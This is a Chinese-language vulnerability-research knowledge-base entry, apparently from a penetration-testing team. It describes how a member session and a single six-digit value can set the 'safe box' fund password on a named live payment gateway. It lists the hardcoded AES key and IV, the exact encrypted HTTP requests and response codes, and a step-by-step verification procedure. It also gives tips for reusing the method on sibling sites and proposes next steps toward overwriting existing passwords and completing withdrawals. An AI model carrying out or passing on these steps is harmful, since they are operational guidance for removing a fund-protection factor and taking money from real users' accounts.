# df-client /balance/setSafePassword：保险箱密码仅凭会员会话 + 单个 6 位 pwd 即可自设（资金第二因子解除）

> 一句话：`safeBalance`（保险箱）→ 主余额的划转门由「保险箱密码」把守，而这个密码只需「有效会员会话 + 单个 6 位数字」就能设。
> 判定锚点不是 `setSafePassword` 的 `code:200`，而是下游 `transferToBalance` 的同一请求体错误码 **4014「保险箱密码错误」→ 4001「余额不足」** 的翻转。

## 适用面 / 前置条件
- 目标：**df 线**会员网关（Spring Cloud Gateway + `df-client` 微服务，路径前缀 `/df-client/*`）。本次实测生产宿主 `gw.aolantu.cn`，商户码 `AA88`，TLS 证书过期（必须 `-k`）。
- **一个有效会员 JWT**：`Authorization` 放 JWT **原值，不加 `Bearer`**。此类站点会员注册链通常可自动化，因此「有会话」不是强门槛（会话劫持 / 令牌泄露 / 自注册量号均可到达本条）。
- 信封：`body = base64(AES-128-CBC-PKCS7(JSON, key, IV))`，**key = IV = `64xiq4pD8WQPKlG0`**（16 字节 ASCII，前端 bundle 硬编码）。请求还带 token 信封 + HMAC-SHA1 sign —— 复用现成客户端（`dfcall.py` 的 `build_df/parse`），不要手搓。
- 固定头：`M: AA88`（商户码，按站替换）/ `Ct: 2` / `x-sys: 1` / `Content-Type: application/json`。
- 信道：`curl --noproxy '*' -k` 直连（走平台代理 = 假阴性）；串行 pacing，同一 `(host × path × body)` 只发一次、间隔 ≥6s。

## 去重 / 同族对照
| 条目 | 接口 | 资金因子 | 关系 |
|---|---|---|---|
| 本条 | `/df-client/balance/setSafePassword` | 保险箱 `safeBalance` → 主余额划转 | —— |
| kb#27377 | `/df-client/balance/setPayPassword` | 提现/支付的支付密码 | 同网关、同信封、**不同接口、不同因子**，不重复 |
| kb#1203 | `/rns-client/balance/setPayPassword` | rns 线同形缺陷（判 negative，链路另有封堵） | 同族产品线实例 |

识别同族特征：端点名一致（`setSafePassword` / `setPayPassword` / `transferToBalance` / `transferToSafety` / `allBalance`）、AES 信封 key=IV=`64xiq4pD8WQPKlG0`、头族 `M/Ct/x-sys`；差异在商户码（AA88 / S2MF）、`Ct`（2 / 6）、宿主与路径前缀。**同一线内不要重复建条目，跨线实例才单独记。**

## 前端真实契约（离线 bundle 佐证，用于确认字段名，不要盲试）
```js
o.A.post("df-client/balance/setSafePassword", { pwd: e })                      // 单字段
o.A.post("df-client/balance/transferToBalance", { pwd: t, amount: e })         // 双字段
o.A.post("df-client/balance/transferToSafety",  { pwd: t, amount: e })         // 双字段（反向划入保险箱）
```
字段名只有 `pwd` / `amount`。拿 `password` / `safePwd` / `oldPwd` 去试只会得到字段级 400 假阴性。

## 步骤（五发差分，唯一变量 = 是否已设保险箱密码）

### 0) B0 基线：钱在哪
```http
POST /df-client/balance/allBalance HTTP/2
Host: <gw>
Authorization: <会员 JWT 原值，不加 Bearer>
M: AA88
Ct: 2
x-sys: 1
Content-Type: application/json

<base64(AES({}))>
```
实测：`200 / 192B / md5 736a7d7d5dedac5b712c95947ddac521`
```json
{"body":{"id":"<uid>","balance":0.0,"safeBalance":0.0,"freezeBalance":0.0},"code":200,"msg":"成功","success":true}
```
> `allBalance` 的响应密文在本族是确定性加密（固定 IV），**同一账号同一账面下逐字节可比**——这是「零资金变动」的免费证据，务必在首尾各做一次。

### 1) P1 密码门基线：证明卡在保险箱密码
```http
POST /df-client/balance/transferToBalance
Authorization: <会员 JWT 原值>
M: AA88, Ct: 2, x-sys: 1
Content-Type: application/json

<base64(AES({"amount":1,"pwd":"<任意6位数字>"}))>
```
实测：`200 / 108B / md5 5b4109222874cbe27d569f6476c7acc1`
```json
{"body":null,"code":4014,"msg":"保险箱密码错误","success":false}
```
> `4014` 同时证明两件事：`amount=1` 已穿过金额合法性校验；唯一剩余门就是保险箱密码。

### 2) E1 设密（决定性命中）
```http
POST /df-client/balance/setSafePassword
Authorization: <会员 JWT 原值>
M: AA88, Ct: 2, x-sys: 1
Content-Type: application/json

<base64(AES({"pwd":"<同一个6位数字>"}))>
```
实测：`200 / 88B / md5 4c3c20eff6442b1e4172c9080d6daa5a`
```json
{"body":null,"code":200,"msg":"成功","success":true}
```
> body 里**只有 `pwd` 一个业务字段**。没有短信验证码、没有实名、没有旧密码、没有手机绑定校验。

### 3) P3 复测同一请求体（唯一可信判据）
把步骤 1 的**完全相同**的请求再发一次：
```json
{"amount":1,"pwd":"<同一个6位数字>"}   → 200 / 88B / md5 3a3a4e168e8b6de0ee095e8d4cee4bbc
{"body":null,"code":4001,"msg":"余额不足","success":false}
```
**4014 → 4001** ⇒ 密码校验已通过，自设的密码被下游真实消费，只剩余额闸门。

### 4) P4 回查 allBalance
同一账号重放步骤 0：密文与 B0 **逐字节相同**（本次三金额仍全 `0.0`）⇒ 全程零资金变动，本条已证范围止于「第二因子可被解除」。

## 判据（必须同时成立，缺一不写）
1. `allBalance` 能读到 `safeBalance` 字段（证明确实存在保险箱账目，不是自造接口）。
2. `transferToBalance{amount:1}` 在未设密态返回 **4014「保险箱密码错误」**（而不是 400/4001/404）——证明密码门真实存在且位置在余额校验之前。
3. `setSafePassword` 单字段 `{"pwd":...}` 返回 `code:200 success:true`。
4. **同一请求体**复测由 4014 翻 **4001「余额不足」**；且时序必须是「先 4014 → 再设密 → 才 4001」。
   - 反向排除：若 `4001` 在密码校验之前就返回，那翻转不构成因子被解除的证据。本条的先后时序直接排除了该可能。
5. 首尾 `allBalance` 密文逐字节相同（无面值变动）。

## 定级边界（诚实口径，别虚高）
- **observed**：保险箱密码——保护 `safeBalance` → 主余额划转的资金第二因子——对任意持有有效会员会话者可零前置设定；「设定生效」由下游 4014→4001 的错误码翻转直接证明，而非由 `code:200` 推断。
- **未自证（故定 medium，不上调）**：测试账号 `balance` / `safeBalance` 均为 `0.0`，未产生任何账面增量、未出款、未提现。「保险箱内有余额时用自设密码划到主余额再提现」这一步需要目标账号本身有 `safeBalance`，本轮无法自足验证。
- **未测**：只验证了「未设置态下首设」；**能否覆盖已有保险箱密码未测——若能覆盖，危害应上调**（这条是下次复用的首选增量点）。
- 报告里必须把「可自设第二因子」与「可实际把钱划出来」分开写。

## 已证否路线（负值轴，别重复踩）
`transferToBalance` / `transferToSafety` 对 `amount=-1` 与 `amount=-0.01`（补 `pwd` 后）均返回
`200 / 108B / md5 3316557328607e36ade4e83b2877ee54 → {"code":400,"msg":"金额不能为零"}`，
且前后三次 `allBalance` 密文逐字节不变 ⇒ 该站对负值/零值有显式判负，**不存在负值自增/反向划转套利**。不要在这条上继续投入。

## 常见失败原因
| 现象 | 原因 / 处理 |
|---|---|
| `code:5004`「登录状态已失效」 | token 过期，或 `Authorization` 加了 `Bearer`；本族用**原值** |
| `code:4014` 一直是 4014 | 没设密就去转，或设密用的 6 位与转账用的不一致；必须同一值、同一会话 |
| `code:400`「金额不能为零」 | `amount` 为 0 或负；换成 `1`，这不是漏洞是判负 |
| `code:400`「保险箱密码错误」但 set 返回 200 | set 是伪成功；改走「写前读 / 写后读 + 下游错误码翻转」判定，别信回执文案 |
| 裸 404 / 双层包裹 404 | 路径前缀错（df 线 `/df-client/*`，rns 线 `/rns-client/*`），或信封包裹方式错 |
| 结构性 400 / 解密失败 | body 没按 AES-128-CBC-PKCS7 加密对，或 key/IV 不是 `64xiq4pD8WQPKlG0` |
| 明文 JSON 直接发 | 被加密门挡住；必须 AES 信封 + token 信封 + HMAC-SHA1 sign |
| `000` / TLS EOF / 响应被改写 | 走了平台代理，加 `--noproxy '*'`；该宿主证书过期还需 `-k` |
| 响应密文每次不同 | 有的同族站 IV 随机，此时不能拿 md5 比，改用解密后 JSON 的金额字段比 |

## 复用要点
- 这类「设置资金密码」接口的正确判据永远是**下游错误码翻转**（或写前读/写后读），不是设置接口的回执文案。
- 只要设置动作缺短信 / 实名 / 旧密码中的任意一项，该「资金密码」就只是会话的附属物，不构成独立第二因子。
- 换站复用只改三处：`GW` 域名、`M` 商户码、必要时 `Ct` 值；端点名、信封参数、字段名同族通用。
- 下一步该验的增量：① 已设置态能否被覆盖（危害上调点）；② 目标账号 `safeBalance > 0` 时的 `transferToBalance` → 提现全链闭环。